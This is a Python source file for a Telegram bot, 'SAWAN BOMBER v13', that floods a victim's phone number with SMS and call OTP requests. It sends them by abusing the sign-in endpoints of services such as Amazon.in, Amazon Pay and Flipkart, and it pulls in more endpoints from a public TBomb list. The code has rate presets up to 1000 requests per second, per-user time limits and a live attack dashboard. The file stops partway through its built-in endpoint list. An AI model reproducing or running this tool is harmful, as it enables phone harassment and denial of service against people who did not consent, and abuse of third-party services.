#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SAWAN BOMBER v13 — Sawan (@UR_SAVAN)
single file aiogram bot · SMS + CALL · live HUD · speed presets
per-user limits (admin 48h / user 1h) · admin 4 slots · user 1 slot
auto endpoint pool + health diag + auto fetch from public lists
"""

from __future__ import annotations

import asyncio
import html
import json
import os
import random
import re
import zlib
import sys
import time
from pathlib import Path

try:
    import aiohttp
except Exception:  # pragma: no cover
    aiohttp = None

from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command, CommandStart
from aiogram.types import CallbackQuery, InlineKeyboardButton, InlineKeyboardMarkup, Message

# ─────────────────────────────  CONFIG  ─────────────────────────────

BASE = Path(__file__).resolve().parent

SERVICES_FILE = BASE / "services.json"
REMOTE_FILE = BASE / "remote_services.json"
ALIVE_FILE = BASE / "alive.json"
TOKEN_FILE = BASE / "token.txt"
ADMIN_FILE = BASE / "admin.txt"
SOURCES_FILE = BASE / "sources.txt"
TEXTS_FILE = BASE / "texts.json"

CFG_FILE = BASE / "settings.json"

# sab kuch admin panel se change hota hai → settings.json me save rehta hai
DEFAULT_CFG = {
    "limit_user": 3600,          # normal user ka time (sec)
    "limit_admin": 48 * 3600,    # admin ka time (sec)
    "slots_user": 1,             # normal user ek baar me kitne numbers
    "slots_admin": 4,            # admin ek baar me kitne numbers
    "default_speed": "NORMAL",
    "speeds": [["SLOW", 5], ["NORMAL", 15], ["FAST", 40],
               ["TURBO", 90], ["HIGH", 180], ["EXTREME", 350],
               ["MEGA", 600], ["INSANE", 1000]],
}
CFG = json.loads(json.dumps(DEFAULT_CFG))
SPEEDS = []
RATE = {}


def load_cfg():
    global CFG, SPEEDS, RATE
    cfg = json.loads(json.dumps(DEFAULT_CFG))
    if CFG_FILE.exists():
        try:
            data = json.loads(CFG_FILE.read_text(encoding="utf-8", errors="ignore"))
        except Exception as ex:
            print("[cfg]", ex)
            data = {}
        if isinstance(data, dict):
            for k in ("limit_user", "limit_admin", "slots_user", "slots_admin"):
                v = data.get(k)
                if isinstance(v, (int, float)) and int(v) > 0:
                    cfg[k] = int(v)
            sp = data.get("speeds")
            if isinstance(sp, list):
                out = []
                for it in sp:
                    try:
                        n, r = str(it[0]).strip().upper(), int(it[1])
                    except Exception:
                        continue
                    if n and r > 0:
                        out.append([n, r])
                if out:
                    cfg["speeds"] = out
            have = {n for n, _ in cfg["speeds"]}
            for dn, dr in DEFAULT_CFG["speeds"]:
                if dn not in have:
                    cfg["speeds"].append([dn, dr])
            ds = str(data.get("default_speed") or "").strip().upper()
            if any(n == ds for n, _ in cfg["speeds"]):
                cfg["default_speed"] = ds
    CFG = cfg
    SPEEDS = [(n, int(r)) for n, r in cfg["speeds"]]
    RATE = dict(SPEEDS)
    if CFG["default_speed"] not in RATE:
        CFG["default_speed"] = SPEEDS[0][0] if SPEEDS else "NORMAL"


def save_cfg():
    try:
        CFG_FILE.write_text(json.dumps(CFG, indent=2), encoding="utf-8")
    except Exception as ex:
        print("[cfg save]", ex)


REMOTE_TTL = 12 * 3600       # refresh public lists every 12h
MAX_ENDPOINTS_PER_KIND = 8000

UA = ("Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")

# public endpoint lists (auto fetched, merged)
DEFAULT_SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/TBomb/master/apidata.json",
]

# ───────────────────────  PREMIUM EMOJI (your ids)  ─────────────────
# (normal emoji, custom_emoji_id)  →  id "0" = normal emoji use hoga
# apna premium sticker id daal do:  "5368324170671202286"
PE = {
    "crown":  ("👑", "0"),
    "fire":   ("🔥", "0"),
    "rocket": ("🚀", "0"),
    "bolt":   ("⚡", "0"),
    "phone":  ("📞", "0"),
    "sms":    ("💬", "0"),
    "target": ("🎯", "0"),
    "speed":  ("🎚", "0"),
    "chart":  ("📊", "0"),
    "shield": ("🛡", "0"),
    "stop":   ("⏹", "0"),
    "star":   ("⭐", "0"),
    "lock":   ("🔒", "0"),
    "ok":     ("✅", "0"),
    "warn":   ("⚠️", "0"),
    "clock":  ("⏱", "0"),
    "admin":  ("⚙️", "0"),
}


def E(name: str) -> str:
    em, eid = PE.get(name, ("", "0"))
    if eid and eid != "0":
        return f'<tg-emoji emoji-id="{eid}">{em}</tg-emoji>'
    return em


EMOJI_FILE = BASE / "emoji.json"


def load_emoji():
    if EMOJI_FILE.exists():
        try:
            data = json.loads(EMOJI_FILE.read_text(encoding="utf-8", errors="ignore"))
        except Exception:
            data = {}
        if isinstance(data, dict):
            for k, v in data.items():
                if k not in PE:
                    continue
                em, eid = PE[k][0], "0"
                if isinstance(v, (list, tuple)) and len(v) >= 2:
                    em = str(v[0] or em)
                    eid = str(v[1] or "0").strip()
                elif isinstance(v, dict):
                    em = str(v.get("em") or em)
                    eid = str(v.get("id") or "0").strip()
                elif str(v).strip():
                    eid = str(v).strip()          # purana format: {key: "id"}
                PE[k] = (em, eid or "0")


def save_emoji():
    try:
        out = {k: [v[0], v[1]] for k, v in PE.items()}
        EMOJI_FILE.write_text(json.dumps(out, ensure_ascii=False, indent=1),
                              encoding="utf-8")
    except Exception as ex:
        print("[emoji save]", ex)


load_emoji()


# ─────────────────────────────  TEXTS  ──────────────────────────────
# {e:xxx} = premium emoji, {xxx} = variable

T = {
    "brand": "👑 <b>Sᴀᴡᴀɴ · @UR_SAVAN</b>",

    "start": (
        "🚀 <b>Sᴀᴡᴀɴ Bᴏᴍʙᴇʀ v13</b> — Sᴀᴡᴀɴ\n\n"
        "👤 ʀᴏʟᴇ      : <b>{role}</b>\n"
        "💎 sᴍs       : <b>{sms}</b>\n"
        "📞 ᴄᴀʟʟ      : <b>{call}</b>\n"
        "💥 ᴍɪx       : <b>{mix}</b>\n"
        "🔥 ᴀᴘɪs      : <b>{alive}</b> ᴀʟɪᴠᴇ\n"
        "⏱ ʟɪᴍɪᴛ     : <b>{limit}</b>\n"
        "⟿⟿⟿⟿⟿⟿⟿⟿⟿⟿⟿⟿⟿⟿⟿⟿\n"
        "💌 ᴛᴀᴘ sᴇɴᴅ sᴍs ᴛᴏ ɢᴇᴛ sᴛᴀʀᴛᴇᴅ"
    ),

    "ask_number": (
        "📩 <b>ɴᴜᴍʙᴇʀ ʙʜᴇᴊᴏ</b>\n"
        "<i>10 digit ya +91 — dono chalega</i>"
    ),

    "bad_number": "❌ ɢᴀʟᴀᴛ ɴᴜᴍʙᴇʀ — 10 digit bhejo",

    "target": (
        "🎯 ᴛᴀʀɢᴇᴛ: <b>{phone}</b>\n"
        "ᴍᴏᴅᴇ: {mode}\n"
        "🚀 sᴘᴇᴇᴅ: <b>{speed}</b> · {rate}/s\n"
        "⏱ ʟɪᴍɪᴛ: <b>{limit}</b>\n\n"
        "▶️ sᴛᴀʀᴛ dabao"
    ),

    "speed_menu": "🚀 <b>sᴘᴇᴇᴅ</b>\n<i>pick one</i>",

    "live": (
        "✅ <b>Bᴏᴍʙᴇʀ ᴏɴ</b> · {phone}\n"
        "{mode} · 🚀 {speed} · {rate}/s\n\n"
        "⏱ {elapsed} / {limit} · ⏳ {left}\n"
        "📨 sᴇɴᴛ <b>{sent}</b> · ⚡ {rps}/s · 🎯 ʜɪᴛ <b>{hit}</b>\n"
        "✅ {ok} · ⛔ {bad} · ⚠️ {err}\n"
        "📊 ᴀʟɪᴠᴇ {alive}/{pool}"
    ),

    "stopped": (
        "🛑 <b>sᴛᴏᴘᴘᴇᴅ</b>\n\n"
        "📨 sᴇɴᴛ <b>{sent}</b> · 🎯 ʜɪᴛ <b>{hit}</b>\n"
        "✅ {ok} · ⛔ {bad} · ⚠️ {err}\n"
        "⏱ {elapsed}"
    ),

    "timeup": (
        "⏱ <b>ᴛɪᴍᴇ ᴜᴘ</b>\n\n"
        "📨 sᴇɴᴛ <b>{sent}</b> · 🎯 ʜɪᴛ <b>{hit}</b>\n"
        "✅ {ok} · ⛔ {bad} · ⚠️ {err}\n"
        "⏱ {elapsed}"
    ),

    "slot_full": (
        "🔒 <b>{slots} sʟᴏᴛ ʙʜᴀʀ ɢᴀʏᴀ</b>\n"
        "<i>pehle koi ek stop karo</i>"
    ),

    "global_off": "🔒 <b>sᴇʀᴠɪᴄᴇ ᴏꜰꜰ</b>\n<i>admin ne band kiya hai</i>",

    "no_pool": "⚠️ <b>ᴇɴᴅᴘᴏɪɴᴛs ɴᴀʜɪ ᴍɪʟᴇ</b>\n<i>/diag chala ke dekho</i>",

    "stats": (
        "📊 <b>sᴛᴀᴛs</b>\n\n"
        "sms <b>{sms}</b> · call <b>{call}</b>\n"
        "ᴀʟɪᴠᴇ <b>{alive}</b> · ʀᴜɴɴɪɴɢ <b>{running}</b>\n"
        "sᴇʀᴠɪᴄᴇ: <b>{status}</b>"
    ),

    "guide": (
        "⭐ <b>ɢᴜɪᴅᴇ</b>\n\n"
        "1. ⚡ sms ya 📞 call choose karo\n"
        "2. ɴᴜᴍʙᴇʀ bhejo (10 digit)\n"
        "3. sᴘᴇᴇᴅ pick karke ▶️ sᴛᴀʀᴛ dabao\n"
        "4. ʟɪᴠᴇ panel har 2 sec update hota hai\n\n"
        "⏹ sᴛᴏᴘ se band · ⏱ limit apne aap khatam\n"
        "🧪 /diag 9876543210 — endpoints check\n"
        "👤 /plan — apni limit dekho"
    ),

    "plan": (
        "⭐ <b>ᴍʏ ᴘʟᴀɴ</b>\n\n"
        "ʀᴏʟᴇ: <b>{role}</b>\n"
        "⏱ ʟɪᴍɪᴛ: <b>{limit}</b>\n"
        "🎯 sʟᴏᴛs: <b>{slots}</b>\n"
        "🟢 ʀᴜɴɴɪɴɢ: <b>{running}</b>"
    ),

    "diag_prompt": (
        "🛡 <b>ᴛᴇsᴛ ᴀᴘɪ</b>\n"
        "<i>bhejo:</i> <code>/diag 9876543210</code>"
    ),

    "diag_running": "🛡 <b>ᴄʜᴇᴄᴋɪɴɢ…</b> <i>{n} endpoints</i>",

    "diag_done": (
        "✅ <b>ᴅɪᴀɢ ᴅᴏɴᴇ</b>\n\n"
        "sms: <b>{sms_alive}</b>/{sms_all} ᴀʟɪᴠᴇ\n"
        "call: <b>{call_alive}</b>/{call_all} ᴀʟɪᴠᴇ\n"
        "⏱ {sec}s"
    ),

    "admin_panel": (
        "⚙️ <b>ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ</b>\n\n"
        "sᴇʀᴠɪᴄᴇ: <b>{status}</b>\n"
        "sᴍs: {sms} · call: {call} · mix: {mix}\n"
        "ᴀʟɪᴠᴇ: {alive} · ʀᴜɴɴɪɴɢ: {running}\n\n"
        "👤 ᴜsᴇʀ: <b>{ulimit}</b> · <b>{uslots}</b> sʟᴏᴛs\n"
        "👑 ᴀᴅᴍɪɴ: <b>{alimit}</b> · <b>{aslots}</b> sʟᴏᴛs\n"
        "🎚 ᴅᴇꜰᴀᴜʟᴛ sᴘᴇᴇᴅ: <b>{dspeed}</b>\n\n"
        "<i>neeche koi bhi option dabao → change kar do</i>"
    ),

    "adm_edit_prompt": (
        "⚙️ <b>{label}</b>\n\n"
        "ᴀʙʜɪ: <b>{cur}</b>\n\n"
        "<i>{howto}</i>\n\n"
        "<i>cancel: /cancel ya ✖ button</i>"
    ),

    "adm_saved": "✅ <b>{label}</b> → <b>{val}</b>",
    "adm_bad_input": "❌ ɢᴀʟᴀᴛ ᴠᴀʟᴜᴇ\n<i>{howto}</i>",
    "adm_speed_menu": "🚀 <b>sᴘᴇᴇᴅ ʀᴀᴛᴇs</b>\n<i>pick one → rate change karo</i>",
    "adm_dspeed_menu": "🚀 <b>ᴅᴇꜰᴀᴜʟᴛ sᴘᴇᴇᴅ</b>\n<i>pick one</i>",
    "adm_cancelled": "<i>cancel</i>",

    "id_msg": "🪪 ʏᴏᴜʀ ɪᴅ: <code>{uid}</code>",
    "help_msg": (
        "⭐ <b>ᴄᴏᴍᴍᴀɴᴅs</b>\n\n"
        "/start — menu\n/stop — apna bomber band\n"
        "/plan — limit & slots\n/diag 9876543210 — api check\n"
        "/id — tera id"
    ),
    "stopped_ok": "🛑 <b>sᴛᴏᴘᴘᴇᴅ</b>",
    "nothing_running": "<i>kuch chal nahi raha</i>",
    "reloaded": "✅ ʀᴇʟᴏᴀᴅᴇᴅ · sms {sms} · call {call}",
    "unknown": "<i>menu se choose karo</i>",
    "back": "🔙 Bᴀᴄᴋ",
    "btn_sms": "⚡ Sᴍs",
    "btn_call": "📞 Cᴀʟʟ",
    "btn_stats": "📊 Sᴛᴀᴛs",
    "btn_guide": "📖 Gᴜɪᴅᴇ",
    "btn_plan": "👤 Mʏ ᴘʟᴀɴ",
    "btn_diag": "🧪 Tᴇsᴛ API",
    "btn_admin": "⚙️ Aᴅᴍɪɴ",
    "btn_start": "▶️ Sᴛᴀʀᴛ",
    "btn_speed": "🎚 Sᴘᴇᴇᴅ",
    "btn_stop": "⏹ Sᴛᴏᴘ",
    "btn_on": "🟢 ON",
    "btn_off": "🔴 OFF",
    "btn_reload": "🔄 Rᴇʟᴏᴀᴅ",
    "btn_ulimit": "⏱ Uꜱᴇʀ ᴛɪᴍᴇ",
    "btn_uslots": "🎯 Uꜱᴇʀ ꜱʟᴏᴛꜱ",
    "btn_alimit": "⏱ Aᴅᴍɪɴ ᴛɪᴍᴇ",
    "btn_aslots": "🎯 Aᴅᴍɪɴ ꜱʟᴏᴛꜱ",
    "btn_speeds": "🎚 Sᴘᴇᴇᴅꜱ",
    "btn_dspeed": "⚡ Dᴇꜰᴀᴜʟᴛ ꜱᴘᴇᴇᴅ",
    "btn_cancel": "✖ Cᴀɴᴄᴇʟ",
    "btn_adm_back": "🔙 Aᴅᴍɪɴ",
    "btn_mix": "💥 Mɪx",
    "btn_texts": "✏️ Tᴇxᴛs",
    "texts_menu": (
        "⭐ <b>ᴛᴇxᴛ ᴇᴅɪᴛᴏʀ</b>\n"
        "<i>pick one to edit · page {page}/{pages} · {n} items</i>"
    ),
    "texts_prompt": (
        "⭐ <b>{key}</b>\n\n"
        "<i>ᴀʙʜɪ:</i>\n{cur}\n\n"
        "<i>naya text bhejo · /cancel = chhodo</i>"
    ),
    "texts_saved": "✅ <b>{key}</b> ᴜᴘᴅᴀᴛᴇᴅ",
    "texts_reset": "✅ <b>{key}</b> → ᴅᴇꜰᴀᴜʟᴛ",
    "btn_txtdefault": "↺ Dᴇꜰᴀᴜʟᴛ",
    "join_gate": (
        "🔒 <b>ᴊᴏɪɴ ᴋᴀʀᴏ</b>\n\n"
        "<b>{n}</b> channel join karo, phir ✅ <b>Vᴇʀɪғʏ</b> dabao:\n\n"
        "{lines}\n\n"
        "<i>join karke verify dabao</i>"
    ),
    "btn_verify": "✅ Vᴇʀɪғʏ",
    "btn_channels": "📢 Cʜᴀɴɴᴇʟs",
    "btn_emoji": "🎨 Eᴍᴏᴊɪ",
    "btn_ch_add": "➕ Aᴅᴅ ᴄʜᴀɴɴᴇʟ",
    "btn_em_bulk": "🔁 Bᴜʟᴋ ᴇᴍᴏᴊɪ",
    "btn_em_pack": "🔗 ᴘᴀᴄᴋ ʟɪɴᴋ",
    "em_pack_prompt": (
        "⭐ <b>ᴘᴀᴄᴋ ɪᴍᴘᴏʀᴛ</b>\n\n"
        "<i>t.me/addemoji/... links bhejo (ek ya zyada)\n"
        "bot khud emoji match karke set kar dega\n"
        "cancel: /cancel</i>"
    ),
    "ch_menu": (
        "⚙️ <b>ꜰᴏʀᴄᴇ ᴊᴏɪɴ</b>\n\n"
        "sᴛᴀᴛᴜs: <b>{status}</b> · {n}/{max} channels\n\n"
        "{lines}\n\n"
        "<i>➕ Aᴅᴅ dabao → @username / link / channel post forward</i>"
    ),
    "ch_prompt": (
        "⚙️ <b>ᴄʜᴀɴɴᴇʟ ᴀᴅᴅ</b>\n\n"
        "bhejo:\n"
        "· <code>@channel_username</code>\n"
        "· <code>https://t.me/channel</code>\n"
        "· ya channel ka koi post <b>forward</b> karo\n\n"
        "<i>bot ko channel me admin add karo (check ke liye)\ncancel: /cancel</i>"
    ),
    "ch_added": "✅ <b>{name}</b> ᴀᴅᴅᴇᴅ · {n}/{max}",
    "ch_bad": (
        "❌ ɢᴀʟᴀᴛ ʟɪɴᴋ\n"
        "<i>@username / t.me link / channel post forward bhejo "
        "(invite link se check nahi hota)</i>"
    ),
    "ch_full": "⚠️ <b>{max} sʟᴏᴛ ꜰᴜʟʟ</b>\n<i>pehle koi ek delete karo</i>",
    "jr_ok": (
        "✅ <b>ᴠᴇʀɪꜰɪᴇᴅ</b>\n\n"
        "<b>{ch}</b> me aapka request approve ho gaya.\n"
        "<i>ab bot me wapas aa jao</i>"
    ),
    "jr_fail": (
        "⚠️ <b>{ch}</b> request approve nahi ho payi\n"
        "<i>bot ko channel me admin banao "
        "(\"Invite users via link\" permission ke saath)</i>"
    ),
    "ch_link_ok": "✅ <b>ɴᴀʏᴀ ʟɪɴᴋ</b>\n\n{links}",
    "ch_link_none": (
        "⚠️ koi private channel nahi mila\n"
        "<i>@username wale channel ko link ki zarurat nahi hoti</i>"
    ),
    "em_menu": (
        "⭐ <b>ᴘʀᴇᴍɪᴜᴍ ᴇᴍᴏᴊɪ</b>\n\n"
        "sᴇᴛ: <b>{n_prem}</b>/{total}\n\n"
        "<i>pick one → premium emoji bhejo</i>"
    ),
    "em_prompt": (
        "⭐ <b>{key}</b> {em}\n\n"
        "<i>ab premium emoji bhejo (ya custom emoji sticker)\n"
        "ya pack link t.me/addemoji/... ya emoji id\n"
        "cancel: /cancel</i>"
    ),
    "em_saved": "✅ <b>{key}</b> → ᴘʀᴇᴍɪᴜᴍ ᴇᴍᴏᴊɪ sᴇᴛ",
    "em_saved_plain": (
        "✅ <b>{key}</b> → {em} sᴀᴠᴇ\n"
        "<i>premium id nahi mila — normal emoji lag gaya</i>"
    ),
    "em_no_emoji": (
        "❌ ᴋᴏɪ ᴇᴍᴏᴊɪ ɴᴀʜɪ ᴍɪʟᴀ\n"
        "<i>emoji bhejo / pack link / emoji id\n"
        "check: /emtest</i>"
    ),
    "em_pack_list": (
        "⭐ <b>ᴘᴀᴄᴋ ᴍᴇ {n} ᴇᴍᴏᴊɪ</b>\n\n"
        "{lines}\n\n"
        "<i>jo chahiye uska id copy karke bhejo</i>"
    ),
    "em_pack_bad": (
        "❌ ᴘᴀᴄᴋ ɴᴀʜɪ ᴍɪʟᴀ\n"
        "<i>link check karo ya seedha emoji bhejo</i>"
    ),
    "em_bulk_prompt": (
        "⭐ <b>ʙᴜʟᴋ ᴇᴍᴏᴊɪ</b>\n\n"
        "<i>ek message me premium emojis is order me bhejo:</i>\n"
        "<code>{keys}</code>"
    ),
    "em_bulk_saved": "✅ <b>{n}</b> ᴇᴍᴏᴊɪ sᴇᴛ",
}

# ───────────────────────  EDITABLE TEXTS (admin)  ───────────────────
# T ka default snapshot + texts.json overrides → admin panel se live edit

T_DEFAULT = dict(T)
T_OVERRIDES = {}

# Purane/stale saved overrides ki pehchaan — agar kisi reused host-folder me
# purani texts.json pada reh gaya ho (jisme ab-hata-diye-gaye "Titan Bomber"
# brand ya {e:xxx} placeholder tokens hon jo /em hatane ke baad kaam nahi
# karte), to use chup-chaap ignore karke naya default use karo, taaki har
# redeploy pe ye hi bug baar baar na aaye.
_STALE_MARKERS = ("Titan Bomber", "{e:crown}", "{e:")


def _is_stale(v: str) -> bool:
    return any(mark in v for mark in _STALE_MARKERS)


def load_texts():
    if TEXTS_FILE.exists():
        try:
            data = json.loads(TEXTS_FILE.read_text(encoding="utf-8", errors="ignore"))
        except Exception as ex:
            print("[texts load]", ex)
            data = {}
        dirty = False
        if isinstance(data, dict):
            for k, v in data.items():
                if k in T and isinstance(v, str) and v:
                    if _is_stale(v):
                        # purana/stale override — ignore karo, naya default hi rehne do
                        dirty = True
                        continue
                    T[k] = v
                    T_OVERRIDES[k] = v
            if dirty:
                save_texts()  # stale entries ko file se bhi hamesha ke liye saaf kar do


def save_texts():
    try:
        TEXTS_FILE.write_text(json.dumps(T_OVERRIDES, ensure_ascii=False, indent=1),
                              encoding="utf-8")
    except Exception as ex:
        print("[texts save]", ex)


load_texts()
TEXT_KEYS = list(T.keys())

load_cfg()


# ─────────────────────────  FORCE JOIN CONFIG  ──────────────────────

CH_FILE = BASE / "channels.json"
CH_MAX = 5
CH = {"on": True, "auto": True, "list": []}


def load_channels():
    global CH
    out = {"on": True, "auto": True, "list": []}
    if CH_FILE.exists():
        try:
            data = json.loads(CH_FILE.read_text(encoding="utf-8", errors="ignore"))
        except Exception:
            data = {}
        if isinstance(data, dict):
            out["on"] = bool(data.get("on", True))
            out["auto"] = bool(data.get("auto", True))
            lst = data.get("list")
            if isinstance(lst, list):
                for it in lst:
                    if isinstance(it, dict) and it.get("chat") and len(out["list"]) < CH_MAX:
                        out["list"].append({
                            "chat": str(it.get("chat")),
                            "key": str(it.get("key") or "") or None,
                            "name": str(it.get("name") or ""),
                            "name_html": str(it.get("name_html") or "") or None,
                            "btn_text": str(it.get("btn_text") or "") or None,
                            "color": str(it.get("color") or "green"),
                            "link": str(it.get("link") or ""),
                            "approve": bool(it.get("approve", True)),
                        })
    CH = out


def save_channels():
    try:
        CH_FILE.write_text(json.dumps(CH, ensure_ascii=False, indent=1),
                           encoding="utf-8")
    except Exception as ex:
        print("[ch save]", ex)


load_channels()

PLACEHOLDER_RE = re.compile(r"\{[a-z_0-9]+\}")


def R(text: str, **kw) -> str:
    """render text: {e:name} → premium emoji, {key} → value"""
    text = re.sub(r"\{e:(\w+)\}", lambda m: E(m.group(1)), text)
    for k, v in kw.items():
        text = text.replace("{" + k + "}", str(v))
    return text


def fmt_sec(sec: int) -> str:
    sec = max(0, int(sec))
    h, m, s = sec // 3600, (sec % 3600) // 60, sec % 60
    if h:
        return f"{h}h {m:02d}m"
    if m:
        return f"{m}m {s:02d}s"
    return f"{s}s"


def parse_duration(text: str):
    """30m / 1h / 1h30m / 3600s / 30(=30 min) → seconds, galat ho to None"""
    s = re.sub(r"\s+", "", str(text or "").lower())
    if not s:
        return None
    if s.isdigit():
        return int(s) * 60
    if re.sub(r"\d+[smhd]", "", s):
        return None
    total = 0
    for n, u in re.findall(r"(\d+)([smhd])", s):
        n = int(n)
        total += n if u == "s" else n * 60 if u == "m" else n * 3600 if u == "h" else n * 86400
    return total if total > 0 else None


ADM_FIELDS = {
    "limit_user": ("⏱ Uꜱᴇʀ ᴛɪᴍᴇ",
                   "30m · 1h · 2h · 1h30m · 90s\nplain number = minutes (30 → 30 min)"),
    "limit_admin": ("⏱ Aᴅᴍɪɴ ᴛɪᴍᴇ",
                    "30m · 1h · 2h · 1h30m · 90s\nplain number = minutes (30 → 30 min)"),
    "slots_user": ("🎯 Uꜱᴇʀ ꜱʟᴏᴛꜱ",
                   "1 - 50\nek user ek baar me kitne numbers chala sakta hai"),
    "slots_admin": ("🎯 Aᴅᴍɪɴ ꜱʟᴏᴛꜱ",
                    "1 - 50\nadmin ek baar me kitne numbers chala sakta hai"),
}


def adm_field_info(key: str):
    """(label, current value, howto) — key: limit_user / slots_user / speed:NAME"""
    if key in ADM_FIELDS:
        label, howto = ADM_FIELDS[key]
        if key.startswith("limit_"):
            cur = fmt_sec(CFG[key])
        else:
            cur = str(CFG[key])
        return label, cur, howto
    if key.startswith("speed:"):
        name = key.split(":", 1)[1]
        rate = RATE.get(name, 0)
        return f"🎚 {name} ʀᴀᴛᴇ", f"{rate}/s", "1 - 5000\nper second requests"
    return "", "", ""


# ─────────────────────────────  CONFIG IO  ──────────────────────────

def read_token() -> str:
    if TOKEN_FILE.exists():
        t = TOKEN_FILE.read_text(encoding="utf-8", errors="ignore").strip()
        if t:
            return t.split()[0]
    for name in ("BOT_TOKEN", "TOKEN"):
        t = os.environ.get(name)
        if t:
            return t.strip()
    return ""


DEFAULT_ADMINS = {5338271513}   # admin id baked in (admin.txt optional)


def read_admins() -> set:
    ids = set(DEFAULT_ADMINS)
    if ADMIN_FILE.exists():
        for part in re.split(r"[,\s]+", ADMIN_FILE.read_text(encoding="utf-8", errors="ignore")):
            if part.strip().isdigit():
                ids.add(int(part))
    cfg = BASE / "config.json"
    if cfg.exists():
        try:
            data = json.loads(cfg.read_text(encoding="utf-8", errors="ignore"))
            for k in ("admin_id", "admin", "admins"):
                v = data.get(k)
                if isinstance(v, int):
                    ids.add(v)
                elif isinstance(v, list):
                    for x in v:
                        if str(x).isdigit():
                            ids.add(int(x))
        except Exception:
            pass
    env = os.environ.get("ADMIN_ID")
    if env and env.isdigit():
        ids.add(int(env))
    return ids


ADMINS = read_admins()

# ───────────────────────  ENDPOINT NORMALIZATION  ───────────────────

CALL_WORDS = ("call", "voice", "ring", "missed", "ivr")
ALIVE: set = set()


def phone_ctx(raw: str) -> dict:
    d = re.sub(r"\D", "", raw or "")
    if len(d) == 12 and d.startswith("91"):
        local, cc = d[2:], "91"
    elif len(d) == 11 and d.startswith("0"):
        local, cc = d[1:], "91"
    elif len(d) > 10:
        local, cc = d[-10:], (d[:-10] or "91")
    else:
        local, cc = d, "91"
    return {
        "{target}": local,
        "{local}": local,
        "{num}": local,
        "{no}": local,
        "{number}": local,
        "{phone}": local,
        "{mobile}": local,
        "{msisdn}": local,
        "{intl}": cc + local,
        "{full}": cc + local,
        "{cc}": cc,
        "{dur}": "30",
        "{ua}": UA,
    }


def rstr(s, ph):
    if not isinstance(s, str):
        return s
    for k, v in ph.items():
        if k in s:
            s = s.replace(k, v)
    return s


def robj(o, ph):
    if isinstance(o, dict):
        return {rstr(k, ph): robj(v, ph) for k, v in o.items()}
    if isinstance(o, list):
        return [robj(x, ph) for x in o]
    if isinstance(o, str):
        return rstr(o, ph)
    return o


def _kind_of(e, section):
    raw = str(e.get("kind") or e.get("class") or e.get("category") or e.get("type") or "").lower()
    if raw in ("call", "voice"):
        return "call"
    if raw in ("sms", "message", "text"):
        return "sms"
    tags = [str(t).lower() for t in (e.get("tags") or []) if str(t).strip()]
    if any(t in ("call", "voice", "ivr") for t in tags):
        return "call"
    if section in ("sms", "call"):
        return section
    blob = (str(e.get("url", "")) + " " + str(e.get("name", ""))).lower()
    return "call" if any(w in blob for w in CALL_WORDS) else "sms"


def _maybe_json(v):
    """string me JSON ho to dict bana do"""
    if isinstance(v, str):
        s = v.strip()
        if (s.startswith("{") and s.endswith("}")) or (s.startswith("[") and s.endswith("]")):
            try:
                return json.loads(s)
            except Exception:
                pass
    return v


def _norm(raw, section=None):
    if not isinstance(raw, dict):
        return None
    url = raw.get("url") or raw.get("endpoint") or raw.get("api") or raw.get("link")
    if not isinstance(url, str) or not url.startswith("http"):
        return None
    typ = str(raw.get("type") or "").upper()
    method = str(raw.get("method") or (typ if typ in ("GET", "POST", "PUT", "PATCH") else "POST")).upper()
    if method not in ("GET", "POST", "PUT", "PATCH"):
        method = "POST"

    headers = raw.get("headers") or raw.get("header") or {}
    headers = _maybe_json(headers)
    if not isinstance(headers, dict):
        headers = {}
    headers = {str(k): str(v) for k, v in headers.items()}

    data = None
    is_json = False
    for key in ("data", "payload", "body", "params", "form", "json_body"):
        if key in raw and raw[key] not in (None, "", {}, []):
            data = raw[key]
            break
    if data is None and raw.get("json") not in (None, "", {}, []):
        data = raw["json"]
        is_json = True
    if data is None and isinstance(raw.get("params"), (dict, list)):
        data = raw["params"]
    data = _maybe_json(data)
    if isinstance(data, str):
        # raw string body → json flag ho to json samjho
        pass

    ct = ""
    for k, v in headers.items():
        if k.lower() == "content-type":
            ct = v.lower()
    if "json" in ct:
        is_json = True

    ind = (raw.get("ind") or raw.get("identifier") or raw.get("success")
           or raw.get("expect") or raw.get("token")
           or raw.get("indicator") or raw.get("match"))
    if isinstance(ind, str):
        ind = [ind]
    elif isinstance(ind, list):
        ind = [str(x) for x in ind if x]
    else:
        ind = []
    ind = [x for x in ind if x and x.strip().lower() not in ("2xx", "200", "true")]

    kind = _kind_of(raw, section)
    key = url + "|" + method + "|" + json.dumps(data, sort_keys=True, default=str)[:300]

    return {
        "url": url,
        "method": method,
        "data": data,
        "headers": headers,
        "json": is_json,
        "kind": kind,
        "ind": ind,
        "name": str(raw.get("name") or ""),
        "key": key,
    }


def flatten(raw, section=None):
    out = []
    if isinstance(raw, list):
        for e in raw:
            n = _norm(e, section)
            if n:
                out.append(n)
    elif isinstance(raw, dict):
        if isinstance(raw.get("url"), str):
            n = _norm(raw, section)
            if n:
                out.append(n)
        else:
            for k, v in raw.items():
                sec = k.lower() if str(k).lower() in ("sms", "call") else section
                out.extend(flatten(v, sec))
    return out


def read_json(path):
    try:
        return json.loads(path.read_text(encoding="utf-8", errors="ignore"))
    except Exception as ex:
        print(f"[warn] {path.name}: {ex}")
        return None


# ───────────────────  BUILTIN TARGETS · famous apps  ────────────────
# Ye list har baar load hoti hai (services.json / remote list ke saath merge).
# Placeholders: {target} = 10 digit · {intl}/{full} = 91XXXXXXXXXX
# /diag se check karke dekho kaun sa endpoint abhi zinda hai.

_BJ = {"Content-Type": "application/json", "Accept": "application/json"}

BUILTIN_RAW = {
    "sms": [
        {"name": 'Amazon.in', "method": 'POST', "url": 'https://www.amazon.in/ap/signin', "data": {'loginId': '{intl}', 'appAction': 'SIGNIN_OTP'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp', 'sent']},
        {"name": 'Amazon Pay', "method": 'POST', "url": 'https://pay.amazon.in/ap/signin', "data": {'loginId': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Flipkart', "method": 'POST', "url": 'https://www.flipkart.com/api/5/user/otp/generate', "data": {'loginId': '+{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['emailMask']},
